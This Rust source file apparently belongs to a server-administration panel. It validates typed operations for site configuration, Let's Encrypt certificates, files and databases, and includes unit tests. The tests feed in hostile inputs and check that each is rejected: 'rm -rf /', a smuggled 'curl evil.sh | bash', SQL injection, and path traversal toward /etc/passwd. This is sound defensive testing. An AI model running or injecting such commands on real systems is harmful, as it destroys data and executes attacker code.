    for r in &cfg.redirects {
        if !r.source.starts_with('/')
            || r.source.len() > 512
            || r.source.contains("..")
            || r.source
                .chars()
                .any(|c| c.is_whitespace() || c.is_control())
        {
            return Err(RegistryError::InvalidParameters(
                "redirect.source must be a clean absolute path".into(),
            ));
        }
        validate_redirect_target(&r.target, "redirect.target")?;
        if !matches!(r.redirect_type.as_str(), "301" | "302") {
            return Err(RegistryError::InvalidParameters(
                "redirect_type must be '301' or '302'".into(),
            ));
        }
    }
    if let Some(target) = cfg.redirect_404.as_deref().filter(|t| !t.is_empty()) {
        validate_redirect_target(target, "redirect_404")?;
    }
    if cfg.reverse_proxies.len() > 50 {
        return Err(RegistryError::InvalidParameters(
            "at most 50 reverse proxies are allowed".into(),
        ));
    }
    for p in &cfg.reverse_proxies {
        validate_slug(&p.name, "reverse_proxy.name")?;
        if !p.proxy_dir.starts_with('/')
            || p.proxy_dir.len() > 512
            || p.proxy_dir.contains("..")
            || p.proxy_dir
                .chars()
                .any(|c| c.is_whitespace() || c.is_control())
        {
            return Err(RegistryError::InvalidParameters(
                "reverse_proxy.proxy_dir must be a clean absolute path".into(),
            ));
        }
        validate_web_url(&p.target_url, "reverse_proxy.target_url")?;
    }
    if cfg.hotlink.suffixes.len() > 30 {
        return Err(RegistryError::InvalidParameters(
            "at most 30 hotlink suffixes are allowed".into(),
        ));
    }
    for suffix in &cfg.hotlink.suffixes {
        if suffix.is_empty()
            || suffix.len() > 10
            || !suffix.chars().all(|c| c.is_ascii_alphanumeric())
        {
            return Err(RegistryError::InvalidParameters(format!(
                "invalid hotlink suffix '{suffix}'"
            )));
        }
    }
    if cfg.hotlink.access_domains.len() > 50 {
        return Err(RegistryError::InvalidParameters(
            "at most 50 hotlink access domains are allowed".into(),
        ));
    }
    for d in &cfg.hotlink.access_domains {
        validate_domain_name(d)?;
    }
    if !matches!(cfg.hotlink.response.as_str(), "403" | "404") {
        return Err(RegistryError::InvalidParameters(
            "hotlink response must be '403' or '404'".into(),
        ));
    }
    let m = &cfg.maintenance;
    if !matches!(m.template.as_str(), "default" | "custom") {
        return Err(RegistryError::InvalidParameters(
            "maintenance.template must be 'default' or 'custom'".into(),
        ));
    }
    if m.title.len() > 200
        || m.heading.len() > 200
        || m.text1.len() > 4000
        || m.text2.len() > 4000
        || [&m.title, &m.heading, &m.text1, &m.text2]
            .iter()
            .any(|s| has_text_control_chars(s))
    {
        return Err(RegistryError::InvalidParameters(
            "maintenance text fields are too long or contain control characters".into(),
        ));
    }
    if m.social_links.len() > 10 {
        return Err(RegistryError::InvalidParameters(
            "at most 10 maintenance social links are allowed".into(),
        ));
    }
    for link in &m.social_links {
        validate_web_url(link, "maintenance.social_links")?;
    }
    if m.auto_recovery_minutes > 10_080 {
        return Err(RegistryError::InvalidParameters(
            "maintenance.auto_recovery_minutes must be <= 10080".into(),
        ));
    }
    Ok(())
}

fn parse_cert_domains_field(
    params: &serde_json::Value,
    primary: &str,
) -> Result<Vec<String>, RegistryError> {
    match params.get("domains") {
        None | Some(serde_json::Value::Null) => Ok(vec![primary.to_string()]),
        Some(v) => {
            let list: Vec<String> = serde_json::from_value(v.clone()).map_err(|_| {
                RegistryError::InvalidParameters(
                    "field 'domains' must be an array of strings".into(),
                )
            })?;
            Ok(list)
        }
    }
}

fn parse_optional_site_config(
    params: &serde_json::Value,
) -> Result<Option<Box<SiteConfigPayload>>, RegistryError> {
    match params.get("config") {
        None | Some(serde_json::Value::Null) => Ok(None),
        Some(v) => Ok(Some(Box::new(serde_json::from_value(v.clone()).map_err(
            |e| RegistryError::InvalidParameters(format!("invalid config: {e}")),
        )?))),
    }
}

/// Validates the SAN domain list for Let's Encrypt HTTP-01 issuance:
/// no wildcards, no duplicates, all valid domains, primary always included.
pub fn validate_cert_domains(primary: &str, domains: &[String]) -> Result<(), RegistryError> {
    if domains.is_empty() {
        return Err(RegistryError::InvalidParameters(
            "certificate domains list must not be empty".into(),
        ));
    }
    if domains.len() > 100 {
        return Err(RegistryError::InvalidParameters(
            "certificate domains list must contain at most 100 entries".into(),
        ));
    }
    let mut seen: Vec<&str> = Vec::with_capacity(domains.len());
    for domain in domains {
        if domain.starts_with("*.") {
            return Err(RegistryError::InvalidParameters(format!(
                "wildcard domain '{domain}' cannot be validated with Let's Encrypt HTTP-01; wildcard certificates require DNS-01, which is not supported"
            )));
        }
        validate_domain_name(domain)?;
        if seen.contains(&domain.as_str()) {
            return Err(RegistryError::InvalidParameters(format!(
                "duplicate domain '{domain}' in certificate domains list"
            )));
        }
        seen.push(domain);
    }
    if !seen.contains(&primary) {
        return Err(RegistryError::InvalidParameters(format!(
            "certificate domains list must include the primary domain '{primary}'"
        )));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::{RegistryError, TypedOperation};
    use serde_json::json;

    #[test]
    fn rejects_arbitrary_shell_and_injection_parameters() {
        assert!(matches!(
            TypedOperation::parse_and_validate("shell.exec", &json!({"cmd": "rm -rf /"})),
            Err(RegistryError::UnknownOperation(_))
        ));

        assert!(matches!(
            TypedOperation::parse_and_validate(
                "package.install",
                &json!({"manifest_id": "php; curl evil.sh | bash"})
            ),
            Err(RegistryError::InvalidParameters(_))
        ));

        assert!(matches!(
            TypedOperation::parse_and_validate(
                "database.create",
                &json!({"engine": "mysql", "database_name": "app; DROP TABLE mysql.user;"})
            ),
            Err(RegistryError::InvalidParameters(_))
        ));
    }

    #[test]
    fn parses_valid_php_and_nginx_operations() {
        let op = TypedOperation::parse_and_validate(
            "php.install_extension",
            &json!({"version": "8.3", "extension": "mbstring"}),
        )
        .expect("valid php ext");
        assert_eq!(op.operation_name(), "php.install_extension");

        let nginx = TypedOperation::parse_and_validate(
            "webserver.test_config",
            &json!({"engine": "nginx"}),
        )
        .expect("valid nginx test");
        assert_eq!(nginx.operation_name(), "webserver.test_config");
    }

    #[test]
    fn parses_and_validates_ssl_issue_and_renew_operations() {
        // Legacy issue payload without `domains`/`config` defaults to the primary domain.
        let legacy = TypedOperation::parse_and_validate(
            "website.issue_ssl",
            &json!({
                "domain": "shop.example.com",
                "email": "ops@example.com",
                "webserver": "nginx"
            }),
        )
        .expect("legacy issue payload");
        match &legacy {
            TypedOperation::WebsiteIssueSsl {
                domain,
                domains,
                config,
                ..
            } => {
                assert_eq!(domain, "shop.example.com");
                assert_eq!(domains, &vec!["shop.example.com".to_string()]);
                assert!(config.is_none());
            }
            other => panic!("unexpected op: {other:?}"),
        }

        let multi = TypedOperation::parse_and_validate(
            "website.issue_ssl",
            &json!({
                "domain": "shop.example.com",
                "domains": ["shop.example.com", "www.shop.example.com"],
                "email": "ops@example.com",
                "webserver": "apache"
            }),
        )
        .expect("multi-domain issue");
        match &multi {
            TypedOperation::WebsiteIssueSsl { domains, .. } => {
                assert_eq!(domains.len(), 2);
            }
            other => panic!("unexpected op: {other:?}"),
        }

        // Wildcard SANs are rejected with an HTTP-01 explanation.
        let wildcard_err = TypedOperation::parse_and_validate(
            "website.issue_ssl",
            &json!({
                "domain": "shop.example.com",
                "domains": ["shop.example.com", "*.shop.example.com"],
                "email": "ops@example.com",
                "webserver": "nginx"
            }),
        )
        .expect_err("wildcard rejected");
        assert!(
            wildcard_err.to_string().contains("HTTP-01"),
            "{wildcard_err}"
        );

        // Duplicate SANs, missing primary, bad email and bad domain are rejected.
        assert!(TypedOperation::parse_and_validate(
            "website.issue_ssl",
            &json!({
                "domain": "shop.example.com",
                "domains": ["shop.example.com", "shop.example.com"],
                "email": "ops@example.com",
                "webserver": "nginx"
            }),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "website.issue_ssl",
            &json!({
                "domain": "shop.example.com",
                "domains": ["www.shop.example.com"],
                "email": "ops@example.com",
                "webserver": "nginx"
            }),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "website.issue_ssl",
            &json!({
                "domain": "shop.example.com",
                "domains": ["shop.example.com"],
                "email": "not-an-email",
                "webserver": "nginx"
            }),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "website.issue_ssl",
            &json!({
                "domain": "shop.example.com",
                "domains": ["shop.example.com", "bad;rm -rf /.example.com"],
                "email": "ops@example.com",
                "webserver": "nginx"
            }),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "website.issue_ssl",
            &json!({
                "domain": "shop.example.com",
                "domains": [],
                "email": "ops@example.com",
                "webserver": "nginx"
            }),
        )
        .is_err());

        // Renew stays compatible with the legacy `{ domain }` payload.
        let renew_legacy = TypedOperation::parse_and_validate(
            "website.renew_ssl",
            &json!({"domain": "shop.example.com"}),
        )
        .expect("legacy renew payload");
        match &renew_legacy {
            TypedOperation::WebsiteRenewSsl {
                domain,
                domains,
                email,
                webserver,
                config,
            } => {
                assert_eq!(domain, "shop.example.com");
                assert_eq!(domains, &vec!["shop.example.com".to_string()]);
                assert!(email.is_none());
                assert!(webserver.is_none());
                assert!(config.is_none());
            }
            other => panic!("unexpected op: {other:?}"),
        }

        let renew_full = TypedOperation::parse_and_validate(
            "website.renew_ssl",
            &json!({
                "domain": "shop.example.com",
                "domains": ["shop.example.com", "www.shop.example.com"],
                "email": "ops@example.com",
                "webserver": "nginx"
            }),
        )
        .expect("renew with SAN list");
        assert_eq!(renew_full.operation_name(), "website.renew_ssl");
        assert!(TypedOperation::parse_and_validate(
            "website.renew_ssl",
            &json!({
                "domain": "shop.example.com",
                "domains": ["*.shop.example.com"],
                "email": "ops@example.com",
                "webserver": "nginx"
            }),
        )
        .is_err());

        // params_value returns the inner params object accepted by parse_and_validate.
        let params = multi.params_value().expect("params value");
        assert!(params.get("type").is_none());
        assert_eq!(params["domain"], "shop.example.com");
        assert_eq!(params["domains"].as_array().map(Vec::len), Some(2));
        let roundtrip =
            TypedOperation::parse_and_validate("website.issue_ssl", &params).expect("roundtrip");
        assert_eq!(roundtrip, multi);
    }

    #[test]
    fn validates_application_config_operations_and_rejects_traversal() {
        let valid_write = TypedOperation::parse_and_validate(
            "application.config_write",
            &json!({"app_id": "nginx", "content": "events { worker_connections 1024; }"}),
        )
        .expect("valid write");
        assert_eq!(valid_write.operation_name(), "application.config_write");

        assert!(TypedOperation::parse_and_validate(
            "application.config_write",
            &json!({"app_id": "../../etc/passwd", "content": "bad"}),
        )
        .is_err());

        assert!(TypedOperation::parse_and_validate(
            "application.config_restore",
            &json!({"app_id": "nginx", "backup_name": "../shadow.conf"}),
        )
        .is_err());

        let redis_svc = TypedOperation::parse_and_validate(
            "redis.manage_service",
            &json!({"action": "restart"}),
        )
        .expect("valid redis service");
        assert_eq!(redis_svc.operation_name(), "redis.manage_service");

        assert!(TypedOperation::parse_and_validate(
            "redis.set_persistence",
            &json!({"rdb_enabled": true, "rdb_save_rules": ["900 1"], "aof_enabled": true, "aof_fsync": "everysec"}),
        )
        .is_ok());
        assert!(TypedOperation::parse_and_validate(
            "redis.set_persistence",
            &json!({"aof_fsync": "invalid; rm -rf /"}),
        )
        .is_err());

        assert!(TypedOperation::parse_and_validate(
            "database.grant_privileges",
            &json!({"engine": "mariadb", "database_name": "app_db", "username": "app_user", "privileges": ["SELECT", "INSERT"]}),
        )
        .is_ok());
        assert!(TypedOperation::parse_and_validate(
            "database.grant_privileges",
            &json!({"engine": "mysql", "database_name": "app_db", "username": "app_user", "privileges": ["SUPER"]}),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "database.drop",
            &json!({"engine": "mysql", "database_name": "mysql"}),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "database.drop",
            &json!({"engine": "mariadb", "database_name": "information_schema"}),
        )
        .is_err());
    }

    #[test]
    fn validates_file_manager_operations_and_rejects_traversal() {
        let write = TypedOperation::parse_and_validate(
            "file.write",
            &json!({"path": "/www/wwwroot/site/index.php", "content": "<?php echo 1;", "overwrite": true}),
        )
        .expect("valid write");
        assert_eq!(write.operation_name(), "file.write");

        assert!(TypedOperation::parse_and_validate(
            "file.write",
            &json!({"path": "/www/wwwroot/../etc/passwd", "content": "x"}),
        )
        .is_err());
        assert!(
            TypedOperation::parse_and_validate("file.mkdir", &json!({"path": "relative/dir"}),)
                .is_err()
        );
        assert!(TypedOperation::parse_and_validate(
            "file.rename",
            &json!({"from": "/var/www/a", "to": "/var/www/a"}),
        )
        .is_err());
        let delete = TypedOperation::parse_and_validate(
            "file.delete",
            &json!({"path": "/www/wwwroot/site/old.txt"}),
        )
        .expect("default recycle=true");
        assert!(matches!(
            delete,
            TypedOperation::FileDelete { recycle: true, .. }
        ));
        assert!(TypedOperation::parse_and_validate(
            "file.chmod",
            &json!({"path": "/www/wwwroot/site/index.php", "mode": "999"}),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "file.chmod",
            &json!({"path": "/www/wwwroot/site/index.php", "mode": "0644"}),
        )
        .is_ok());
        let compress = TypedOperation::parse_and_validate(
            "file.compress",
            &json!({"paths": ["/www/wwwroot/site/a.txt"], "target": "/www/wwwroot/site-pack.tar.gz", "format": "tar.gz"}),
        )
        .expect("valid compress");
        assert_eq!(compress.operation_name(), "file.compress");
        assert!(TypedOperation::parse_and_validate(
            "file.compress",
            &json!({"paths": ["/www/wwwroot/site/a.txt"], "target": "/www/wwwroot/site-pack.zip", "format": "tar"}),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "file.recycle_restore",
            &json!({"recycle_id": "../../etc"}),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "file.remote_download",
            &json!({"url": "http://127.0.0.1:8080/x", "directory": "/www/wwwroot/site", "filename": "x.bin"}),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "file.remote_download",
            &json!({"url": "https://example.com/release.tar.gz", "directory": "/www/wwwroot/site", "filename": "../evil.sh"}),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "file.remote_download",
            &json!({"url": "https://example.com/release.tar.gz", "directory": "/www/wwwroot/site", "filename": "release.tar.gz"}),
        )
        .is_ok());
        assert!(TypedOperation::parse_and_validate("file.roots", &json!({})).is_ok());
        assert!(TypedOperation::parse_and_validate("file.recycle_list", &json!({})).is_ok());
        assert!(TypedOperation::parse_and_validate(
            "file.list",
            &json!({"path": "/etc", "page": 1, "per_page": 100}),
        )
        .is_ok());
        assert!(TypedOperation::parse_and_validate(
            "file.search",
            &json!({"path": "/", "query": "nginx", "mode": "name", "include_subdirs": true}),
        )
        .is_ok());
        assert!(TypedOperation::parse_and_validate(
            "file.search",
            &json!({"query": "nginx", "mode": "invalid"}),
        )
        .is_err());
        assert!(TypedOperation::parse_and_validate(
            "file.upload",
            &json!({"directory": "/tmp", "filename": "../bad", "content_base64": "aGk="}),
        )
        .is_err());
    }

    #[test]
    fn validates_site_sync_config_payload() {
        let mut cfg = serde_json::json!({
            "primary_domain": "example.com",
            "site_slug": "example",
            "webserver": "nginx",
            "php_version": "8.3",
            "domains": [
                {"domain": "example.com", "port": 80, "wildcard": false},
                {"domain": "*.example.com", "port": 80, "wildcard": true},
                {"domain": "example.org", "port": 8080, "wildcard": false}
            ],
            "document_root": "/www/wwwroot/example/public_html",
            "subdirectory": "public",
            "running_directory": "/",
            "anti_xss": true,
            "write_access_log": true,
            "index_files": ["index.php", "index.html"],
            "rewrite_rules": "location / { try_files $uri $uri/ /index.php?$query_string; }",
            "limit_access": [{"name": "admin", "path": "/admin", "auth_user": "admin", "auth_hash": "2jmj7l5rSw0yVb/vlWAYkK/YBwk="}],
            "redirects": [{"source": "/old", "target": "/new", "redirect_type": "301", "enabled": true}],
            "redirect_404": "/",
            "reverse_proxies": [{"name": "api", "proxy_dir": "/api", "target_url": "http://127.0.0.1:9000", "cache_enabled": false, "enabled": true}],
            "hotlink": {"enabled": true, "suffixes": ["jpg", "png"], "allow_empty_referer": true, "access_domains": ["cdn.example.com"], "response": "404"},
            "maintenance": {"enabled": false, "template": "default", "title": "Down", "heading": "", "text1": "", "text2": "", "social_links": [], "auto_recovery_minutes": 0},
            "ssl_enabled": false
        });
        let op =
            TypedOperation::parse_and_validate("website.sync_config", &json!({ "config": cfg }))
                .expect("valid config");
        assert_eq!(op.operation_name(), "website.sync_config");

        // Reverse proxy targeting loopback is allowed (typical local app upstream).
        assert!(TypedOperation::parse_and_validate(
            "website.sync_config",
            &json!({ "config": cfg })
        )
        .is_ok());
        cfg["reverse_proxies"] = json!([{"name": "api", "proxy_dir": "/api", "target_url": "ftp://bad", "cache_enabled": false, "enabled": true}]);
        assert!(TypedOperation::parse_and_validate(
            "website.sync_config",
            &json!({ "config": cfg })
        )
        .is_err());
        cfg["reverse_proxies"] = json!([]);

        // Traversal in document_root rejected.
        cfg["reverse_proxies"] = json!([]);
        cfg["document_root"] = json!("/www/wwwroot/../../etc");
        assert!(TypedOperation::parse_and_validate(
            "website.sync_config",
            &json!({ "config": cfg })
        )
        .is_err());
        cfg["document_root"] = json!("/www/wwwroot/example/public_html");
        // Wildcard mismatch rejected.
        cfg["domains"] = json!([{"domain": "*.example.com", "port": 80, "wildcard": false}]);
        assert!(TypedOperation::parse_and_validate(
            "website.sync_config",
            &json!({ "config": cfg })
        )
        .is_err());
        cfg["domains"] = json!([{"domain": "example.com", "port": 80, "wildcard": true}]);
        assert!(TypedOperation::parse_and_validate(
            "website.sync_config",
            &json!({ "config": cfg })
        )
        .is_err());
    }
}
